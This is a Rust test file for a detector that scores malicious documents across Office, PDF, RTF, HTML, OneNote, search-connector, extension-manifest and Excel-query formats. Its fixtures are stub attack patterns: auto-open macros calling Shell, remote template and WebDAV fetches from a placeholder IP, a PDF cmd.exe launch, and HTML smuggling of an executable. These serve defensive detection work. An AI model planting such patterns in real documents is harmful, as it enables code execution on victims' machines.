use super::unsplit;
use crate::detect::{
   documents::{
      Hit,
      Part,
      check_excel_query,
      check_extension_manifest,
      check_html,
      check_office_old,
      check_office_zip,
      check_one_note,
      check_pdf,
      check_rtf,
      check_windows_link,
      extract_strings,
   },
   files::latin1,
};

fn weight(hits: &[Hit]) -> u8 {
   hits.first().map_or(0, |hit| hit.weight)
}

fn part<'a>(name: &'a str, text: &'a str) -> Part<'a> {
   Part { name, text }
}

#[test]
fn documents_that_carry_code() {
   assert_eq!(
      weight(&check_office_zip(&[part(
         "word/vbaProject.bin",
         "Attribute VB_Name\nDocument_Open\nShell"
      )])),
      3
   );
   assert_eq!(
      weight(&check_office_zip(&[part("xl/vbaProject.bin", "Module1")])),
      2
   );
   assert_eq!(
      weight(&check_office_zip(&[part(
         "word/_rels/settings.xml.rels",
         r#"<Relationship Type="http://x/attachedTemplate" Target="https://203.0.113.5/t.dotm" TargetMode="External"/>"#,
      )])),
      3
   );
   assert_eq!(weight(&check_office_old("_VBA_PROJECT\nAutoOpen")), 3);
   assert_eq!(
      weight(&check_pdf(
         "<< /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>"
      )),
      3
   );
   assert_eq!(weight(&check_pdf("<< /Type /Launch /F (cmd.exe) >>")), 3);
   assert!(check_pdf("<< /Type /Page /URI (https://example.com) >>").is_empty());
   assert_eq!(
      weight(&check_rtf(
         r"{\rtf1{\object\objupdate{\*\objdata 0105000002000000}}}"
      )),
      3
   );
   let smuggling = unsplit(&format!(
      r#"<script>const b=new Blob([atob("TVq·QAA{}")]);a.download="x.exe";a.click()</script>"#,
      "A".repeat(4000)
   ));
   assert_eq!(weight(&check_html(&smuggling, false)), 3);
   assert_eq!(
      weight(&check_html(
         r#"<form><input type="password" name="p"></form>"#,
         false
      )),
      2
   );
   assert!(check_html("<html><body><h1>Hi</h1></body></html>", false).is_empty());
   assert_eq!(weight(&check_one_note("embedded: invoice.hta clicked")), 3);
   assert_eq!(
      weight(&check_windows_link(
         r"<searchConnectorDescription><url>\\203.0.113.5@80\DavWWWRoot</url>"
      )),
      3
   );
   assert_eq!(
      weight(&check_extension_manifest(
         r#"{"manifest_version":3,"permissions":["cookies"],"host_permissions":["<all_urls>"]}"#
      )),
      3
   );
   assert!(
      check_extension_manifest(r#"{"manifest_version":3,"permissions":["storage"]}"#).is_empty()
   );
}

#[test]
fn no_false_alarms_on_ordinary_documents() {
   let mut seed = 0x2545_f491_u32;
   let noise = (0..20_000)
      .map(|_| {
         seed ^= seed << 13;
         seed ^= seed >> 17;
         seed ^= seed << 5;
         (seed & 0xff) as u8
      })
      .collect::<Vec<_>>();
   let pdf = format!(
      "1 0 obj << /Length 5 >> stream\n/JS /AA /Launch x.js /EmbeddedFile {}\nendstream endobj",
      latin1(&noise)
   );
   assert!(check_pdf(&pdf).is_empty());
   assert_eq!(
      weight(&check_pdf(
         "<< /AcroForm << >> /AA << /K << /S /JavaScript /JS (AFNumber_Format(2)) >> >> >>"
      )),
      1
   );
   assert!(
      check_pdf(
         "<< /Type /EmbeddedFile >> << /Type /Filespec /F (factur-x.xml) /UF (factur-x.xml) >>"
      )
      .is_empty()
   );
   assert_eq!(
      weight(&check_pdf(&unsplit(
         "<< /Type /EmbeddedFile >> << /Type /Filespec /F (Rechnung.ex·e) >>"
      ))),
      3
   );
   assert!(
      !check_html(
         r#"<script>const u=URL.createObjectURL(new Blob(["a,b"]));</script><a download="data.csv" href="x">CSV</a>"#,
         false
      )
      .iter()
      .any(|hit| hit.weight >= 2)
   );
}

#[test]
fn excel_queries_and_strings() {
   assert_eq!(
      weight(&check_excel_query("WEB\n1\nhttps://203.0.113.5/q", "iqy")),
      2
   );
   assert!(check_excel_query("WEB\n1\n", "iqy").is_empty());
   assert_eq!(
      weight(&check_excel_query("ID;P\nC;X1;Y1;EEXEC(\"x\")", "slk")),
      3
   );
   let strings = extract_strings(
      b"\x00\x01Attribute VB_Name\x00\x02A\x00u\x00t\x00o\x00O\x00p\x00e\x00n\x00",
      1 << 20,
   );
   assert!(strings.contains("Attribute VB_Name"));
   assert!(strings.contains("AutoOpen"));
}
